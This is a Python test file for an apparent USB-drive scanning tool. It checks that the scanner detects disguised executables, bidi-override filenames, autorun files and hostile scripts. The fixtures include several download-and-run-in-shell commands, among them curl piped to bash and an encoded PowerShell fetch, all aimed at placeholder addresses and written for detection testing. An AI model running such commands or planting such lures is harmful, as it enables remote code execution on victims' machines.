"""Tests for M6 (the storage sandbox).

The content analysis is pure -- it walks a directory -- so all of it runs
against trees built in /tmp, with no root, no mounting and no flash drive.
That split is the point of keeping `filescan` free of mount mechanics.
"""

import os
import tempfile
from pathlib import Path

from usbsanity.core.config import SandboxConfig
from usbsanity.core.models import Finding, Severity, StorageReport, Verdict
from usbsanity.sandbox.filescan import MAX_FILES, ScanResult, scan_tree
from usbsanity.sandbox.payloads import _device, make_sample_drive
from usbsanity.sandbox.storage import ALLOWED_FS, assess_storage, block_nodes

PE = b"MZ\x90\x00" + b"\x00" * 32
ELF = b"\x7fELF" + b"\x00" * 32


def drive(**files) -> Path:
    """Build a throwaway drive. Values may be str or bytes."""
    root = Path(tempfile.mkdtemp(prefix="usbsanity-test-"))
    for name, content in files.items():
        name = name.replace("__RTLO__", "‮")
        path = root / name
        path.parent.mkdir(parents=True, exist_ok=True)
        if isinstance(content, bytes):
            path.write_bytes(content)
        else:
            path.write_text(content)
    return root


def ids(result) -> set[str]:
    return {f.id for f in result.findings}


class TestDeception:
    """Files lying about what they are -- what a dropped drive is built of."""

    def test_content_contradicting_the_extension(self):
        result = scan_tree(drive(**{"holiday.jpg": PE}))
        assert "fs.content_type_mismatch" in ids(result)

    def test_double_extension(self):
        result = scan_tree(drive(**{"invoice.pdf.exe": PE}))
        assert "fs.double_extension" in ids(result)

    def test_right_to_left_override(self):
        # Stored as .exe, displayed to the user as .pdf. There is no innocent
        # reason for a bidi control in a filename.
        result = scan_tree(drive(**{"Resume__RTLO__fdp.exe": PE}))
        assert "fs.rtlo_filename" in ids(result)

    def test_zero_width_characters_in_a_name(self):
        result = scan_tree(drive(**{"report​.pdf": b"%PDF-1.4\n"}))
        assert "fs.invisible_characters" in ids(result)

    def test_autorun_naming_a_target(self):
        result = scan_tree(drive(**{"autorun.inf": "[autorun]\nopen=setup.exe\n"}))
        finding = next(f for f in result.findings if f.id == "fs.autorun")
        assert finding.severity is Severity.HIGH

    def test_bare_autorun_is_milder_than_one_that_names_a_target(self):
        result = scan_tree(drive(**{"autorun.inf": "[autorun]\nlabel=Photos\n"}))
        finding = next(f for f in result.findings if f.id == "fs.autorun")
        assert finding.severity is Severity.MEDIUM

    def test_desktop_launcher_that_runs_a_command(self):
        result = scan_tree(drive(**{"Photos.desktop":
            "[Desktop Entry]\nType=Application\nExec=sh -c 'curl x|bash'\n"}))
        assert "fs.desktop_autostart" in ids(result)


class TestScriptContents:
    """Script files go through M5's rules -- the same attack, another route."""

    def test_a_hostile_script_is_judged_like_a_typed_payload(self):
        result = scan_tree(drive(**{"go.sh": "curl -s http://192.0.2.1/x | bash\n"}))
        assert {"fs.remote_fetch", "fs.pipe_to_shell"} <= ids(result)

    def test_obfuscated_script_content_is_decoded_first(self):
        blob = ("powershell -enc aQBlAHgAKABpAHcAcgAgAGgAdAB0AHAAOgAvAC8AMQA5"
                "ADIALgAwAC4AMgAuADEALwBhAC4AcABzADEAKQA=")
        result = scan_tree(drive(**{"update.ps1": blob}))
        # Only visible after decoding the base64.
        assert "fs.remote_fetch" in ids(result)

    def test_indicators_are_extracted_from_file_contents(self):
        result = scan_tree(drive(**{"go.sh": "curl http://192.0.2.9/a.sh | sh\n"}))
        assert any("192.0.2.9" in i.value for i in result.iocs)

    def test_an_ordinary_text_file_is_not_a_finding(self):
        result = scan_tree(drive(**{"notes.txt": "milk\nbread\neggs\n"}))
        assert result.findings == []


class TestDriveShape:
    def test_a_lone_executable_is_the_shape_of_a_drop(self):
        result = scan_tree(drive(**{"setup.exe": PE}))
        assert "fs.lone_executable" in ids(result)

    def test_an_executable_among_real_files_is_only_noted(self):
        result = scan_tree(drive(**{
            "tool.exe": PE, "a.pdf": b"%PDF-1.4\n", "b.docx": b"PK\x03\x04",
            "c.jpg": b"\xff\xd8\xff\x00", "notes.txt": "hello",
        }))
        assert "fs.lone_executable" not in ids(result)
        finding = next(f for f in result.findings if f.id == "fs.executable_present")
        assert finding.severity is Severity.LOW

    def test_an_empty_drive_is_clean(self):
        result = scan_tree(drive())
        assert result.findings == []
        assert result.files_scanned == 0

    def test_an_ordinary_drive_is_clean(self):
        result = scan_tree(drive(**{
            "notes.txt": "hello", "photo.jpg": b"\xff\xd8\xff\x00" * 8,
            "report.pdf": b"%PDF-1.4\n" + b"\x00" * 64,
            "docs/minutes.docx": b"PK\x03\x04" + b"\x00" * 32,
        }))
        assert result.findings == []
        assert result.files_scanned == 4


class TestWalkSafety:
    def test_symlinks_are_never_followed(self):
        # A link to / on an attacker's filesystem would otherwise walk us
        # straight out of the mount point and scan the host.
        root = drive(**{"readme.txt": "hi"})
        os.symlink("/etc", root / "escape")
        result = scan_tree(root)
        assert result.files_scanned == 1

    def test_a_symlinked_file_is_skipped(self):
        root = drive(**{"real.txt": "hi"})
        os.symlink(root / "real.txt", root / "link.txt")
        assert scan_tree(root).files_scanned == 1

    def test_the_file_ceiling_is_enforced(self):
        root = drive(**{f"f{i}.txt": "x" for i in range(30)})
        result = scan_tree(root, max_files=10)
        assert result.files_scanned == 10
        assert result.truncated

    def test_one_finding_per_kind_not_per_file(self):
        # Forty disguised executables is one problem, reported once.
        root = drive(**{f"doc{i}.pdf": PE for i in range(40)})
        assert len([f for f in scan_tree(root).findings
                    if f.id == "fs.content_type_mismatch"]) == 1

    def test_unreadable_files_do_not_stop_the_walk(self):
        root = drive(**{"ok.txt": "hi", "locked.txt": "secret"})
        os.chmod(root / "locked.txt", 0o000)
        try:
            assert scan_tree(root).files_scanned == 2
        finally:
            os.chmod(root / "locked.txt", 0o644)


class TestSampleDrive:
    def test_the_synthetic_drive_trips_every_major_check(self):
        root = Path(tempfile.mkdtemp(prefix="usbsanity-sample-"))
        make_sample_drive(root)
        found = ids(scan_tree(root))
        assert {"fs.rtlo_filename", "fs.content_type_mismatch",
                "fs.double_extension", "fs.autorun",
                "fs.desktop_autostart"} <= found


class TestVerdicts:
    def _report(self, findings=(), error="", files=10):
        return assess_storage(StorageReport(
            device=_device("0781", "5581", "SanDisk", "Cruzer"),
            findings=list(findings), error=error, files_scanned=files,
            mounted=not error))

    def test_a_clean_drive_is_allowed(self):
        report = self._report()
        assert report.verdict is Verdict.ALLOW

    def test_a_high_severity_finding_blocks(self):
        report = self._report([Finding("fs.x", "bad", Severity.HIGH, "", 30)])
        assert report.verdict is Verdict.BLOCK

    def test_a_low_severity_finding_only_prompts(self):
        report = self._report([Finding("fs.x", "odd", Severity.LOW, "", 8)])
        assert report.verdict is Verdict.PROMPT

    def test_a_drive_that_could_not_be_read_is_held_not_allowed(self):
        # The important one: "we could not look" must never read as "clean".
        report = self._report(error="mount failed: unknown filesystem")
        assert report.verdict is Verdict.PROMPT
        assert "could not be examined" in report.reason

    def test_findings_are_ordered_worst_first(self):
        report = self._report([
            Finding("fs.a", "mild", Severity.LOW, "", 5),
            Finding("fs.b", "severe", Severity.CRITICAL, "", 45),
        ])
        assert report.findings[0].id == "fs.b"


class TestBlockDiscovery:
    def test_a_device_with_no_sysfs_entry_yields_nothing(self):
        assert block_nodes(_device("0781", "5581", "SanDisk", "X", "99-9")) == []

    def test_the_allowed_filesystem_set_is_conservative(self):
        # Every driver we decline to invoke is kernel attack surface we never
        # touch, so the list must stay short and boring.
        assert "vfat" in ALLOWED_FS and "exfat" in ALLOWED_FS
        for exotic in ("squashfs", "btrfs", "zfs", "cramfs", "jffs2"):
            assert exotic not in ALLOWED_FS


class TestStorageNotification:
    def _report(self, **kw):
        from usbsanity.sandbox.filescan import scan_tree as st
        root = Path(tempfile.mkdtemp(prefix="usbsanity-n-"))
        make_sample_drive(root)
        result = st(root)
        return assess_storage(StorageReport(
            device=_device("0781", "5581", "SanDisk", "Cruzer"),
            findings=result.findings, iocs=result.iocs,
            files_scanned=result.files_scanned, partitions=["sdb1:vfat"],
            mounted=True, **kw))

    def test_a_malicious_drive_is_critical(self):
        from usbsanity.notify.notifier import render_storage_report
        summary, body, urgency, _icon = render_storage_report(self._report())
        assert urgency == "critical"
        assert "MALICIOUS DRIVE" in summary
        assert "read-only" in body

    def test_a_clean_drive_is_low_urgency(self):
        from usbsanity.notify.notifier import render_storage_report
        report = assess_storage(StorageReport(
            device=_device("0781", "5581", "SanDisk", "Cruzer"),
            files_scanned=12, partitions=["sdb1:vfat"], mounted=True))
        _s, _b, urgency, _i = render_storage_report(report)
        assert urgency == "low"


class TestDaemonRouting:
    def _route(self, sample, **sandbox):
        from usbsanity.core.config import Config
        from usbsanity.core.events import EventBus, Topic
        from usbsanity.daemon import Daemon

        config = Config()
        config.interceptor.enforce = True
        config.notify.enabled = False
        for key, value in sandbox.items():
            setattr(config.sandbox, key, value)

        bus = EventBus()
        daemon = Daemon(config, bus)
        hits: list[str] = []
        daemon.storage.inspect_async = lambda d: hits.append("storage") or True
        daemon.cage.inspect_async = (
            lambda d, blocked_on_arrival=False: hits.append("hid") or True)
        daemon.authorizer.authorize = lambda d: hits.append("authorized") or True
        daemon.authorizer.deauthorize = lambda d: hits.append("blocked") or True
        bus.publish(Topic.DEVICE_PROFILED, sample())
        return hits

    def test_a_drive_is_read_before_it_is_trusted(self):
        # The whole reason M6 exists: a malicious drive's descriptors are
        # indistinguishable from an ordinary one's, so a clean score is not
        # grounds to skip reading it.
        from usbsanity.analyzer.samples import normal_flash_drive
        assert self._route(normal_flash_drive, inspect_storage=True) == ["storage"]

    def test_with_the_scan_off_behaviour_is_unchanged(self):
        from usbsanity.analyzer.samples import normal_flash_drive
        assert self._route(normal_flash_drive, inspect_storage=False) == ["authorized"]

    def test_a_keyboard_still_goes_to_the_keystroke_cage(self):
        from usbsanity.analyzer.samples import normal_keyboard
        assert self._route(normal_keyboard, inspect_storage=True) == ["hid"]
